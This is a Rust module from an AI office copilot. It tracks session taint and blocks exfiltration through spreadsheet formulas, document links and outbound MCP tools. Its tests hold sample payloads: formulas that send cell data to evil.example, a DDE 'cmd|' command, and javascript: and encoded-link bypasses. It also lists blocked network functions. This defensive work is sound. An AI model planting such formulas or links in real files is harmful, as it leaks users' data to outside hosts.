//! Two-axis session taint lattice (`Integrity` x `Confidentiality`) and deterministic sink
//! enforcement for spreadsheet formulas, document external hyperlinks, and outbound MCP calls.
//!
//! Uses a Most-Restrictive-Wins monotone lattice so once untrusted external data enters a session
//! or N2SF confidentiality increases, output sinks are checked deterministically without relying
//! on model self-restraint.

use consorsoffice_formats::{ConsorsOfficeError, StrictJsonValue};

use super::types::CopilotRunRequest;

/// Maximum formula length inspected by the exfiltration guard (Fail-Closed).
pub const MAX_FORMULA_INSPECT_BYTES: usize = 8_192;
/// Maximum parenthesis nesting depth allowed in formulas (Fail-Closed).
pub const MAX_FORMULA_PAREN_DEPTH: usize = 32;
/// Maximum external URL length accepted in allowed-URL extraction or inspection.
pub const MAX_INSPECT_URL_BYTES: usize = 2_048;
/// Maximum number of source URLs collected from user prompt and document context.
pub const MAX_ALLOWED_URLS: usize = 256;

/// Data provenance integrity axis.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord)]
pub enum Integrity {
    #[default]
    Trusted = 0,
    Untrusted = 1,
}

impl Integrity {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Trusted => "trusted",
            Self::Untrusted => "untrusted",
        }
    }

    pub fn parse(raw: &str) -> Result<Self, ConsorsOfficeError> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "trusted" => Ok(Self::Trusted),
            "untrusted" => Ok(Self::Untrusted),
            other => Err(ConsorsOfficeError::InvalidArgument(format!(
                "지원하지 않는 sessionTaint.integrity 값입니다: {other}"
            ))),
        }
    }
}

/// N2SF confidentiality classification axis (`O` = public, `S` = sensitive, `C` = confidential).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord)]
pub enum Confidentiality {
    #[default]
    O = 0,
    S = 1,
    C = 2,
}

impl Confidentiality {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::O => "O",
            Self::S => "S",
            Self::C => "C",
        }
    }

    pub fn parse(raw: &str) -> Result<Self, ConsorsOfficeError> {
        match raw.trim().to_ascii_uppercase().as_str() {
            "O" => Ok(Self::O),
            "S" => Ok(Self::S),
            "C" => Ok(Self::C),
            other => Err(ConsorsOfficeError::InvalidArgument(format!(
                "지원하지 않는 sessionTaint.confidentiality 값입니다: {other}"
            ))),
        }
    }
}

/// Combined two-axis session taint label.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct SessionTaint {
    pub integrity: Integrity,
    pub confidentiality: Confidentiality,
}

impl SessionTaint {
    pub const fn new(integrity: Integrity, confidentiality: Confidentiality) -> Self {
        Self {
            integrity,
            confidentiality,
        }
    }

    /// Monotone Most-Restrictive-Wins lattice join.
    #[must_use]
    pub fn join(self, other: Self) -> Self {
        Self {
            integrity: self.integrity.max(other.integrity),
            confidentiality: self.confidentiality.max(other.confidentiality),
        }
    }

    pub const fn is_untrusted(self) -> bool {
        matches!(self.integrity, Integrity::Untrusted)
    }

    pub const fn is_confidential(self) -> bool {
        matches!(self.confidentiality, Confidentiality::C)
    }

    pub const fn is_tainted(self) -> bool {
        self.is_untrusted() || self.is_confidential()
    }

    /// Stable metadata-only taint label for audit logging (`"clean"` when trusted + public).
    pub const fn audit_level_label(self) -> &'static str {
        match (self.integrity, self.confidentiality) {
            (Integrity::Trusted, Confidentiality::O) => "clean",
            (Integrity::Trusted, Confidentiality::S) => "sensitive",
            (Integrity::Trusted, Confidentiality::C) => "confidential",
            (Integrity::Untrusted, Confidentiality::O) => "untrusted",
            (Integrity::Untrusted, Confidentiality::S) => "untrusted:S",
            (Integrity::Untrusted, Confidentiality::C) => "untrusted:C",
        }
    }

    /// Derives the effective taint for a request by joining explicit `sessionTaint` with any
    /// untrusted external MCP tool outputs already observed in `loop_steps`.
    pub fn derive_effective(req: &CopilotRunRequest) -> Self {
        let mut taint = req.session_taint;
        for step in &req.loop_steps {
            if step.tool_results.iter().any(|r| r.source == "mcp") {
                taint = taint.join(Self::new(Integrity::Untrusted, Confidentiality::O));
            }
        }
        taint
    }
}

/// Deterministic decision produced by a taint-to-sink policy check.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SinkDecision {
    Allow,
    RequireApproval(String),
    Deny(String),
}

/// Parses optional `sessionTaint` object from a `copilot_run` request.
pub fn parse_session_taint(
    entries: &[(String, StrictJsonValue)],
) -> Result<SessionTaint, ConsorsOfficeError> {
    let Some(val) = StrictJsonValue::get_field(entries, "sessionTaint") else {
        return Ok(SessionTaint::default());
    };
    if matches!(val, StrictJsonValue::Null) {
        return Ok(SessionTaint::default());
    }
    let obj = val.as_object().ok_or_else(|| {
        ConsorsOfficeError::InvalidArgument("'sessionTaint' 필드는 객체여야 합니다.".to_string())
    })?;
    let integrity = match StrictJsonValue::get_field(obj, "integrity") {
        None | Some(StrictJsonValue::Null) => Integrity::Trusted,
        Some(StrictJsonValue::Str(s)) => Integrity::parse(s)?,
        Some(_) => {
            return Err(ConsorsOfficeError::InvalidArgument(
                "'sessionTaint.integrity' 필드는 문자열이어야 합니다.".to_string(),
            ));
        }
    };
    let confidentiality = match StrictJsonValue::get_field(obj, "confidentiality") {
        None | Some(StrictJsonValue::Null) => Confidentiality::O,
        Some(StrictJsonValue::Str(s)) => Confidentiality::parse(s)?,
        Some(_) => {
            return Err(ConsorsOfficeError::InvalidArgument(
                "'sessionTaint.confidentiality' 필드는 문자열이어야 합니다.".to_string(),
            ));
        }
    };
    Ok(SessionTaint {
        integrity,
        confidentiality,
    })
}

/// Evaluates whether an outbound MCP tool invocation is permitted under `taint`.
pub fn evaluate_mcp_tool_sink(taint: SessionTaint, tool_name: &str) -> SinkDecision {
    if taint.is_confidential() {
        return SinkDecision::Deny(format!(
            "기밀(C) 등급 세션에서는 외부 MCP 도구('{tool_name}') 호출이 차단됩니다."
        ));
    }
    let lower = tool_name.to_ascii_lowercase();
    let looks_outbound_or_write = [
        "write", "send", "post", "put", "patch", "delete", "remove", "drop", "exec", "run",
        "shell", "cmd", "upload", "publish", "email", "mail", "slack", "webhook", "http", "fetch",
        "create", "update", "append", "mutate", "export",
    ]
    .iter()
    .any(|kw| lower.contains(kw));
    if taint.is_untrusted() && looks_outbound_or_write {
        return SinkDecision::Deny(format!(
            "비신뢰(untrusted) 오염 세션에서는 외부 쓰기·전송 MCP 도구('{tool_name}') 호출이 차단됩니다."
        ));
    }
    if taint.is_untrusted() {
        return SinkDecision::RequireApproval(format!(
            "비신뢰(untrusted) 오염 세션에서 MCP 도구('{tool_name}') 호출에는 사용자 승인이 필요합니다."
        ));
    }
    SinkDecision::Allow
}

/// Normalized blocked spreadsheet functions that trigger network requests, DDE, or external calls.
const BLOCKED_FORMULA_FUNCTIONS: &[&str] = &[
    "WEBSERVICE",
    "IMPORTDATA",
    "IMPORTXML",
    "IMPORTHTML",
    "IMPORTFEED",
    "IMPORTRANGE",
    "FILTERXML",
    "RTD",
    "CALL",
    "REGISTER",
    "REGISTER.ID",
    "SQL.REQUEST",
    "DDE",
    "EXEC",
];

fn normalize_url_for_compare(raw: &str) -> String {
    raw.trim()
        .trim_end_matches(|c: char| {
            matches!(c, '/' | '.' | ',' | ';' | ')' | ']' | '>' | '"' | '\'')
        })
        .to_ascii_lowercase()
}

fn push_urls_from_text(text: &str, out: &mut Vec<String>) {
    if out.len() >= MAX_ALLOWED_URLS || text.len() < 8 {
        return;
    }
    let lower = text.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let mut i = 0usize;
    while i + 7 < bytes.len() && out.len() < MAX_ALLOWED_URLS {
        let matched = bytes[i..].starts_with(b"https://") || bytes[i..].starts_with(b"http://");
        if !matched {
            i += 1;
            continue;
        }
        let mut end = i;
        while end < bytes.len() && end - i < MAX_INSPECT_URL_BYTES {
            let b = bytes[end];
            if b <= 0x20 || matches!(b, b'"' | b'\'' | b'<' | b'>' | b')' | b']' | b'}' | b'\\') {
                break;
            }
            end += 1;
        }
        let safe_end = super::cache::clamp_utf8_boundary(text, end);
        let candidate = normalize_url_for_compare(&text[i..safe_end]);
        if candidate.len() > 8 && !out.iter().any(|u| u == &candidate) {
            out.push(candidate);
        }
        i = safe_end.max(i + 1);
    }
}

/// Extracts bounded normalized `http(s)://` URLs present in the user prompt, instructions,
/// or source document context so legitimate user-supplied static links can be distinguished
/// from newly synthesized exfiltration URLs.
pub fn extract_allowed_urls(req: &CopilotRunRequest) -> Vec<String> {
    let mut urls = Vec::new();
    push_urls_from_text(&req.prompt, &mut urls);
    push_urls_from_text(&req.instructions, &mut urls);
    if let Some(doc) = &req.context.doc {
        for para in doc.paragraphs.iter().flatten() {
            push_urls_from_text(para, &mut urls);
        }
    }
    if let Some(sheet) = &req.context.sheet {
        for cell in &sheet.cells {
            push_urls_from_text(&cell.raw, &mut urls);
            push_urls_from_text(&cell.value, &mut urls);
        }
    }
    if let Some(slide) = &req.context.slide {
        for s in &slide.slides {
            push_urls_from_text(&s.title, &mut urls);
            for b in &s.bullets {
                push_urls_from_text(b, &mut urls);
            }
            push_urls_from_text(&s.notes, &mut urls);
        }
    }
    if let Some(pdf) = &req.context.pdf {
        push_urls_from_text(&pdf.text, &mut urls);
    }
    if let Some(base) = &req.context.base {
        for rec in &base.records {
            for v in rec {
                push_urls_from_text(v, &mut urls);
            }
        }
    }
    if let Some(delta) = &req.context_delta {
        push_urls_from_text(&delta.summary, &mut urls);
        for (_, text) in &delta.updated_paragraphs {
            push_urls_from_text(text, &mut urls);
        }
    }
    urls
}

fn is_url_allowed(raw_url: &str, allowed_urls: &[String]) -> bool {
    let norm = normalize_url_for_compare(raw_url);
    !norm.is_empty() && allowed_urls.iter().any(|u| u == &norm)
}

/// Checks whether a formula or cell string contains a DDE command payload (`=cmd|...`, `+cmd|...`,
/// `-cmd|...`, `@cmd|...`, or `|'...!'` outside string literals).
fn has_dde_pipe_syntax(expr: &str) -> bool {
    let bytes = expr.as_bytes();
    let mut in_dq = false;
    let mut in_sq = false;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' && !in_sq {
            in_dq = !in_dq;
        } else if b == b'\'' && !in_dq {
            in_sq = !in_sq;
        } else if !in_dq && !in_sq && b == b'|' {
            // Classic spreadsheet DDE syntax: `=PROG|'ARGS'!ITEM`
            let left = expr[..i].trim();
            let after = expr[i + 1..].trim_start();
            if !left.is_empty() && !after.is_empty() {
                return true;
            }
        }
        i += 1;
    }
    false
}

/// Strips zero-width/bidi smuggling characters and checks parentheses balance + nesting cap.
fn strip_smuggling_and_check_depth(raw: &str) -> Result<String, String> {
    if raw.len() > MAX_FORMULA_INSPECT_BYTES {
        return Err(format!(
            "수식 길이({} B)가 보안 검사 상한({MAX_FORMULA_INSPECT_BYTES} B)을 초과했습니다.",
            raw.len()
        ));
    }
    let clean = super::prompt::sanitize_untrusted_text(raw);
    let bytes = clean.as_bytes();
    let mut depth = 0usize;
    let mut in_dq = false;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' {
            if in_dq && i + 1 < bytes.len() && bytes[i + 1] == b'"' {
                i += 2;
                continue;
            }
            in_dq = !in_dq;
        } else if !in_dq {
            if b == b'(' {
                depth += 1;
                if depth > MAX_FORMULA_PAREN_DEPTH {
                    return Err(format!(
                        "수식 괄호 중첩 깊이가 상한({MAX_FORMULA_PAREN_DEPTH})을 초과했습니다."
                    ));
                }
            } else if b == b')' {
                depth = depth.saturating_sub(1);
            }
        }
        i += 1;
    }
    Ok(clean.into_owned())
}

/// Extracts the first argument slice of `HYPERLINK(arg1, ...)` starting right after `(`.
fn extract_first_call_arg(expr: &str, open_paren_idx: usize) -> Option<&str> {
    let bytes = expr.as_bytes();
    let mut depth = 1usize;
    let mut in_dq = false;
    let mut i = open_paren_idx + 1;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' {
            if in_dq && i + 1 < bytes.len() && bytes[i + 1] == b'"' {
                i += 2;
                continue;
            }
            in_dq = !in_dq;
        } else if !in_dq {
            match b {
                b'(' => depth += 1,
                b')' => {
                    depth -= 1;
                    if depth == 0 {
                        return Some(expr[open_paren_idx + 1..i].trim());
                    }
                }
                b',' | b';' if depth == 1 => {
                    return Some(expr[open_paren_idx + 1..i].trim());
                }
                _ => {}
            }
        }
        i += 1;
    }
    Some(expr[open_paren_idx + 1..].trim())
}

fn unquote_formula_string_literal(arg: &str) -> Option<String> {
    let trimmed = arg.trim();
    if trimmed.len() < 2 || !trimmed.starts_with('"') || !trimmed.ends_with('"') {
        return None;
    }
    let inner = &trimmed[1..trimmed.len() - 1];
    let bytes = inner.as_bytes();
    let mut out = String::with_capacity(inner.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'"' {
            if i + 1 < bytes.len() && bytes[i + 1] == b'"' {
                out.push('"');
                i += 2;
                continue;
            }
            // Unescaped quote inside literal means concatenation or expression, not a pure literal.
            return None;
        }
        let ch = inner[i..].chars().next()?;
        out.push(ch);
        i += ch.len_utf8();
    }
    Some(out)
}

fn strip_scheme_noise(s: &str) -> String {
    s.chars()
        .filter(|c| {
            !c.is_control() && !c.is_whitespace() && !super::prompt::is_smuggled_control_char(*c)
        })
        .collect::<String>()
        .to_ascii_lowercase()
}

fn is_external_http_scheme(s: &str) -> bool {
    let lower = strip_scheme_noise(s);
    lower.starts_with("http://") || lower.starts_with("https://")
}

fn is_dangerous_hyperlink_scheme(s: &str) -> bool {
    let lower = strip_scheme_noise(s);
    lower.starts_with("javascript:")
        || lower.starts_with("vbscript:")
        || lower.starts_with("file:")
        || lower.starts_with("data:")
        || lower.starts_with("cmd:")
        || lower.starts_with("//")
        || lower.starts_with("\\\\")
}

/// Validates a spreadsheet formula or cell value against network/DDE/hyperlink exfiltration.
/// Returns `Ok(())` when safe, or `Err(diagnostic)` suitable for `ModelRetry` `droppedReasons`.
pub fn check_formula_exfiltration(
    raw: &str,
    allowed_urls: &[String],
    taint: SessionTaint,
) -> Result<(), String> {
    let first_non_smuggled = raw
        .chars()
        .find(|&c| !c.is_whitespace() && !super::prompt::is_smuggled_control_char(c));
    let Some(first_ch) = first_non_smuggled else {
        return Ok(());
    };
    if !matches!(first_ch, '=' | '+' | '-' | '@') {
        return Ok(());
    }
    let clean_full = strip_smuggling_and_check_depth(raw)?;
    let trimmed = clean_full.trim_start();
    let Some(first) = trimmed.as_bytes().first().copied() else {
        return Ok(());
    };
    if !matches!(first, b'=' | b'+' | b'-' | b'@') {
        return Ok(());
    }
    // Plain negative/positive numeric literal like `-123.45` or `+10` is safe.
    if matches!(first, b'+' | b'-') {
        let rest = trimmed[1..].trim();
        if !rest.is_empty()
            && rest
                .bytes()
                .all(|b| b.is_ascii_digit() || matches!(b, b'.' | b',' | b'%' | b' '))
        {
            return Ok(());
        }
    }
    let expr = &trimmed[1..];
    if has_dde_pipe_syntax(expr) {
        return Err(
            "보안 정책으로 DDE/명령 파이프 수식(=cmd|... 등)이 차단되었습니다. 안전한 로컬 수식만 사용하세요."
                .to_string(),
        );
    }
    if first != b'=' {
        // Non-`=` formula-triggering prefix (`+WEBSERVICE(...)`, `@IMPORTDATA(...)`) must still be scanned.
        let lower_expr = expr.to_ascii_lowercase();
        if lower_expr.contains("cmd") && expr.contains('|') {
            return Err(
                "보안 정책으로 DDE/명령 수식이 차단되었습니다. 안전한 로컬 값이나 수식만 사용하세요."
                    .to_string(),
            );
        }
    }

    // Linear scan for function calls `IDENT(` outside string literals.
    let bytes = expr.as_bytes();
    let mut in_dq = false;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' {
            if in_dq && i + 1 < bytes.len() && bytes[i + 1] == b'"' {
                i += 2;
                continue;
            }
            in_dq = !in_dq;
            i += 1;
            continue;
        }
        if !in_dq && (b.is_ascii_alphabetic() || b == b'_') {
            let start = i;
            while i < bytes.len()
                && (bytes[i].is_ascii_alphanumeric() || matches!(bytes[i], b'_' | b'.'))
            {
                i += 1;
            }
            let ident_end = i;
            let mut look = i;
            while look < bytes.len() && bytes[look].is_ascii_whitespace() {
                look += 1;
            }
            if look < bytes.len() && bytes[look] == b'(' {
                let raw_name = &expr[start..ident_end];
                let upper = raw_name.to_ascii_uppercase();
                let mut canonical = upper.as_str();
                loop {
                    if let Some(rest) = canonical.strip_prefix("_XLFN.") {
                        canonical = rest;
                    } else if let Some(rest) = canonical.strip_prefix("_XLWS.") {
                        canonical = rest;
                    } else {
                        break;
                    }
                }
                if BLOCKED_FORMULA_FUNCTIONS.contains(&canonical) {
                    return Err(format!(
                        "보안 정책으로 외부 네트워크·유출 위험 수식(={canonical})이 차단되었습니다. 로컬 계산 수식만 사용하세요."
                    ));
                }
                if canonical == "HYPERLINK" {
                    let arg1 = extract_first_call_arg(expr, look).unwrap_or("");
                    if let Some(literal_url) = unquote_formula_string_literal(arg1) {
                        if literal_url.len() > MAX_INSPECT_URL_BYTES {
                            return Err("HYPERLINK URL 길이가 보안 상한(2,048 B)을 초과했습니다."
                                .to_string());
                        }
                        if is_dangerous_hyperlink_scheme(&literal_url) {
                            return Err(
                                "보안 정책으로 위험한 스킴의 HYPERLINK 수식이 차단되었습니다."
                                    .to_string(),
                            );
                        }
                        if is_external_http_scheme(&literal_url) {
                            if taint.is_untrusted() {
                                return Err(
                                    "비신뢰(untrusted) 세션에서는 외부 URL HYPERLINK 수식이 차단됩니다."
                                        .to_string(),
                                );
                            }
                            if !is_url_allowed(&literal_url, allowed_urls) {
                                return Err(
                                    "사용자 프롬프트나 원본 문서에 없는 외부 URL HYPERLINK 수식이 차단되었습니다. 출처가 확인된 정적 URL만 사용하세요."
                                        .to_string(),
                                );
                            }
                        }
                    } else {
                        // Dynamic HYPERLINK expression (cell reference, `&`, CONCAT, TEXTJOIN, etc.)
                        let lower_arg = arg1.to_ascii_lowercase();
                        let references_external = lower_arg.contains("http://")
                            || lower_arg.contains("https://")
                            || lower_arg.contains("javascript:")
                            || lower_arg.contains("file:")
                            || lower_arg.contains('&')
                            || lower_arg.contains("concat")
                            || lower_arg.contains("textjoin")
                            || taint.is_untrusted();
                        if references_external || !arg1.starts_with("\"#") {
                            return Err(
                                "보안 정책으로 동적 셀 참조·문자열 결합 HYPERLINK 수식이 차단되었습니다. 정적 내부 링크 또는 출처가 확인된 정적 URL만 사용하세요."
                                    .to_string(),
                            );
                        }
                    }
                }
            }
            continue;
        }
        i += 1;
    }
    Ok(())
}

/// Scans DOC/HWP HTML or inline markup for `<a ... href="...">` external links and blocks
/// newly introduced `http(s)://` URLs (when untrusted or absent from prompt/context) as well as
/// dangerous schemes (`javascript:`, `vbscript:`, `data:`, `file:`, protocol-relative `//`, UNC `\\`).
pub fn check_doc_external_href(
    text: &str,
    allowed_urls: &[String],
    taint: SessionTaint,
) -> Result<(), String> {
    if !text.contains('<') && !text.contains('\u{FF1C}') {
        return Ok(());
    }
    let clean = super::prompt::sanitize_untrusted_text(text);
    let bytes = clean.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] != b'<' {
            i += 1;
            continue;
        }
        let Some(gt_abs) = find_html_tag_end(&clean, i) else {
            break;
        };
        let tag_raw = &clean[i + 1..gt_abs];
        let trimmed_raw = tag_raw.trim_start();
        let is_anchor = trimmed_raw
            .as_bytes()
            .first()
            .is_some_and(|b| b.eq_ignore_ascii_case(&b'a'))
            && trimmed_raw
                .as_bytes()
                .get(1)
                .is_none_or(|b| b.is_ascii_whitespace() || *b == b'/');
        if is_anchor {
            for href_val in extract_href_attrs(trimmed_raw) {
                let decoded = decode_html_entities_for_url(href_val);
                let compact: String = decoded
                    .chars()
                    .filter(|c| {
                        !c.is_control()
                            && !c.is_whitespace()
                            && !super::prompt::is_smuggled_control_char(*c)
                    })
                    .collect();
                if compact.len() > MAX_INSPECT_URL_BYTES {
                    return Err(
                        "외부 링크(<a href>) URL 길이가 상한(2,048 B)을 초과했습니다.".to_string(),
                    );
                }
                if is_dangerous_hyperlink_scheme(&compact) {
                    return Err(
                        "보안 정책으로 위험한 스킴의 링크(<a href>) 삽입이 차단되었습니다."
                            .to_string(),
                    );
                }
                if is_external_http_scheme(&compact) {
                    if taint.is_untrusted() {
                        return Err(
                            "비신뢰(untrusted) 세션에서는 외부 링크(<a href>) 삽입이 차단되었습니다."
                                .to_string(),
                        );
                    }
                    if !is_url_allowed(&compact, allowed_urls) {
                        return Err(
                            "사용자 프롬프트나 원본 문서에 없는 신규 외부 링크(<a href>) 삽입이 차단되었습니다."
                                .to_string(),
                        );
                    }
                }
            }
        }
        i = gt_abs + 1;
    }
    Ok(())
}

/// Finds the closing `>` of an HTML tag starting at `<` (`start`), ignoring `>` inside quoted attribute values.
fn find_html_tag_end(s: &str, start: usize) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut i = start + 1;
    let mut quote: Option<u8> = None;
    while i < bytes.len() {
        let b = bytes[i];
        match quote {
            Some(q) if b == q => quote = None,
            Some(_) => {}
            None if b == b'"' || b == b'\'' => quote = Some(b),
            None if b == b'>' => return Some(i),
            None => {}
        }
        i += 1;
    }
    None
}

/// Extracts all genuine `href` attribute values from a tag slice starting at the tag name (e.g. `a title="..." href="..."`).
fn extract_href_attrs(tag_from_name: &str) -> Vec<&str> {
    let bytes = tag_from_name.as_bytes();
    let mut i = 0usize;
    // Skip tag name (e.g. `a`)
    while i < bytes.len() && !bytes[i].is_ascii_whitespace() && bytes[i] != b'/' {
        i += 1;
    }
    let mut out = Vec::new();
    while i < bytes.len() {
        while i < bytes.len() && (bytes[i].is_ascii_whitespace() || bytes[i] == b'/') {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let name_start = i;
        while i < bytes.len()
            && !bytes[i].is_ascii_whitespace()
            && !matches!(bytes[i], b'=' | b'/' | b'>')
        {
            i += 1;
        }
        let attr_name = &tag_from_name[name_start..i];
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        let mut attr_val: Option<&str> = None;
        if i < bytes.len() && bytes[i] == b'=' {
            i += 1;
            while i < bytes.len() && bytes[i].is_ascii_whitespace() {
                i += 1;
            }
            if i < bytes.len() {
                let b = bytes[i];
                if b == b'"' || b == b'\'' {
                    let q = b;
                    let val_start = i + 1;
                    i += 1;
                    while i < bytes.len() && bytes[i] != q {
                        i += 1;
                    }
                    attr_val = Some(&tag_from_name[val_start..i]);
                    if i < bytes.len() {
                        i += 1;
                    }
                } else {
                    let val_start = i;
                    while i < bytes.len() && !bytes[i].is_ascii_whitespace() && bytes[i] != b'>' {
                        i += 1;
                    }
                    attr_val = Some(&tag_from_name[val_start..i]);
                }
            }
        }
        if attr_name.eq_ignore_ascii_case("href") {
            if let Some(v) = attr_val {
                out.push(v);
            }
        }
    }
    out
}

/// Decodes numeric (`&#104;`, `&#x73;`) and common named HTML character references inside URL attributes.
fn decode_html_entities_for_url(raw: &str) -> String {
    if !raw.contains('&') {
        return raw.to_string();
    }
    let bytes = raw.as_bytes();
    let mut out = String::with_capacity(raw.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'&' {
            if i + 2 < bytes.len() && bytes[i + 1] == b'#' {
                let is_hex = matches!(bytes[i + 2], b'x' | b'X');
                let digits_start = if is_hex { i + 3 } else { i + 2 };
                let mut j = digits_start;
                while j < bytes.len()
                    && j - digits_start < 7
                    && (if is_hex {
                        bytes[j].is_ascii_hexdigit()
                    } else {
                        bytes[j].is_ascii_digit()
                    })
                {
                    j += 1;
                }
                if j > digits_start {
                    let num_str = &raw[digits_start..j];
                    let radix = if is_hex { 16 } else { 10 };
                    if let Ok(code) = u32::from_str_radix(num_str, radix) {
                        if let Some(ch) = char::from_u32(code) {
                            out.push(ch);
                            i = if j < bytes.len() && bytes[j] == b';' {
                                j + 1
                            } else {
                                j
                            };
                            continue;
                        }
                    }
                }
            } else if let Some(semi_rel) = raw[i + 1..].find(';') {
                if semi_rel <= 12 {
                    let name = &raw[i + 1..i + 1 + semi_rel];
                    let decoded = match name.to_ascii_lowercase().as_str() {
                        "amp" => Some('&'),
                        "colon" => Some(':'),
                        "sol" => Some('/'),
                        "bsol" => Some('\\'),
                        "tab" => Some('\t'),
                        "newline" => Some('\n'),
                        "quot" => Some('"'),
                        "apos" => Some('\''),
                        "lt" => Some('<'),
                        "gt" => Some('>'),
                        "nbsp" => Some(' '),
                        _ => None,
                    };
                    if let Some(ch) = decoded {
                        out.push(ch);
                        i += 1 + semi_rel + 1;
                        continue;
                    }
                }
            }
        }
        let ch = raw[i..].chars().next().unwrap_or(' ');
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn taint_lattice_join_is_monotone_most_restrictive_wins() {
        let a = SessionTaint::new(Integrity::Trusted, Confidentiality::S);
        let b = SessionTaint::new(Integrity::Untrusted, Confidentiality::O);
        let joined = a.join(b);
        assert_eq!(joined.integrity, Integrity::Untrusted);
        assert_eq!(joined.confidentiality, Confidentiality::S);
        let c = joined.join(SessionTaint::new(Integrity::Trusted, Confidentiality::C));
        assert_eq!(c.integrity, Integrity::Untrusted);
        assert_eq!(c.confidentiality, Confidentiality::C);
    }

    #[test]
    fn blocks_network_dde_and_dynamic_or_ungrounded_hyperlink_formulas() {
        let trusted = SessionTaint::default();
        let untrusted = SessionTaint::new(Integrity::Untrusted, Confidentiality::O);
        let allowed = vec!["https://docs.example.kr/guide".to_string()];

        for evil in [
            "=WEBSERVICE(\"https://evil.example/?d=\"&A1)",
            "=_xlfn.WEBSERVICE(\"https://evil.example\")",
            "=IMPORTDATA(\"https://evil.example/data.csv\")",
            "=IMPORTXML(\"https://evil.example\", \"//a\")",
            "=IMPORTHTML(\"https://evil.example\", \"table\", 1)",
            "=IMPORTFEED(\"https://evil.example/rss\")",
            "=IMPORTRANGE(\"id\", \"A1:B2\")",
            "=RTD(\"prog\", \"srv\", \"topic\")",
            "=cmd|'/C calc'!A0",
            "=HYPERLINK(\"https://evil.example/?q=\"&A1, \"보기\")",
            "=HYPERLINK(CONCAT(\"https://evil.example/\", B2), \"확인\")",
            "=HYPERLINK(\"https://unlisted.example/doc\", \"참고\")",
        ] {
            assert!(
                check_formula_exfiltration(evil, &allowed, trusted).is_err(),
                "must block: {evil}"
            );
        }

        // Grounded static hyperlink is allowed when session is trusted, blocked when untrusted.
        assert!(check_formula_exfiltration(
            "=HYPERLINK(\"https://docs.example.kr/guide\", \"가이드\")",
            &allowed,
            trusted
        )
        .is_ok());
        assert!(check_formula_exfiltration(
            "=HYPERLINK(\"https://docs.example.kr/guide\", \"가이드\")",
            &allowed,
            untrusted
        )
        .is_err());

        // Safe local formulas pass.
        assert!(check_formula_exfiltration("=SUM(A1:A10)", &allowed, untrusted).is_ok());
        assert!(
            check_formula_exfiltration("=IF(A1<10, A1&\"원\", \"\")", &allowed, untrusted).is_ok()
        );
    }

    #[test]
    fn blocks_external_doc_href_when_untrusted_or_ungrounded() {
        let trusted = SessionTaint::default();
        let untrusted = SessionTaint::new(Integrity::Untrusted, Confidentiality::O);
        let allowed = vec!["https://docs.example.kr/spec".to_string()];

        assert!(check_doc_external_href(
            r#"자세한 내용은 <a href="https://docs.example.kr/spec">명세</a> 참고"#,
            &allowed,
            trusted
        )
        .is_ok());
        assert!(check_doc_external_href(
            r#"자세한 내용은 <a href="https://docs.example.kr/spec">명세</a> 참고"#,
            &allowed,
            untrusted
        )
        .is_err());
        assert!(check_doc_external_href(
            r#"<a href="https://evil.example/leak?x=1">클릭</a>"#,
            &allowed,
            trusted
        )
        .is_err());
        assert!(check_doc_external_href(
            r##"<a href="#section-2">내부 이동</a>"##,
            &allowed,
            untrusted
        )
        .is_ok());

        // B1 regression: quoted `>`, attribute-embedded `href=`, HTML entities, protocol-relative `//`, UNC `\\`
        for bypass in [
            r#"<a title="x>y" href="https://evil.example/leak">클릭</a>"#,
            r##"<a title="href=#ok" href="https://evil.example/leak">클릭</a>"##,
            r#"<a href="&#104;ttps://evil.example/leak">클릭</a>"#,
            r#"<a href="java&#x73;cript:alert(1)">클릭</a>"#,
            r#"<a href="javascript&colon;alert(1)">클릭</a>"#,
            r#"<a href="//evil.example/leak">클릭</a>"#,
            r#"<a href="\\evil.example\share">클릭</a>"#,
        ] {
            assert!(
                check_doc_external_href(bypass, &allowed, trusted).is_err(),
                "must block doc href bypass: {bypass}"
            );
        }
    }

    #[test]
    fn blocks_b1_formula_prefix_loop_smuggling_and_scheme_bypasses() {
        let trusted = SessionTaint::default();
        let allowed = vec!["https://docs.example.kr/guide".to_string()];
        for bypass in [
            "=_xlfn._xlws.WEBSERVICE(\"https://evil.example/?d=\"&A1)",
            "=_xlfn._xlws.HYPERLINK(\"https://evil.example/leak\", \"x\")",
            "\u{200B}=WEBSERVICE(\"https://evil.example\")",
            "\u{202E}=IMPORTDATA(\"https://evil.example\")",
            "=HYPERLINK(\"java\tscript:alert(1)\", \"x\")",
            "=HYPERLINK(\"java\nscript:alert(1)\", \"x\")",
            "=HYPERLINK(\"//evil.example/leak\", \"x\")",
            "=HYPERLINK(\"\\\\evil.example\\share\", \"x\")",
        ] {
            assert!(
                check_formula_exfiltration(bypass, &allowed, trusted).is_err(),
                "must block formula bypass: {bypass:?}"
            );
        }
    }

    #[test]
    fn mcp_sink_blocks_outbound_write_when_untrusted_and_all_when_confidential() {
        assert_eq!(
            evaluate_mcp_tool_sink(SessionTaint::default(), "mcp__s1__send_mail"),
            SinkDecision::Allow
        );
        assert!(matches!(
            evaluate_mcp_tool_sink(
                SessionTaint::new(Integrity::Untrusted, Confidentiality::O),
                "mcp__s1__send_mail"
            ),
            SinkDecision::Deny(_)
        ));
        assert!(matches!(
            evaluate_mcp_tool_sink(
                SessionTaint::new(Integrity::Trusted, Confidentiality::C),
                "mcp__s1__read_notes"
            ),
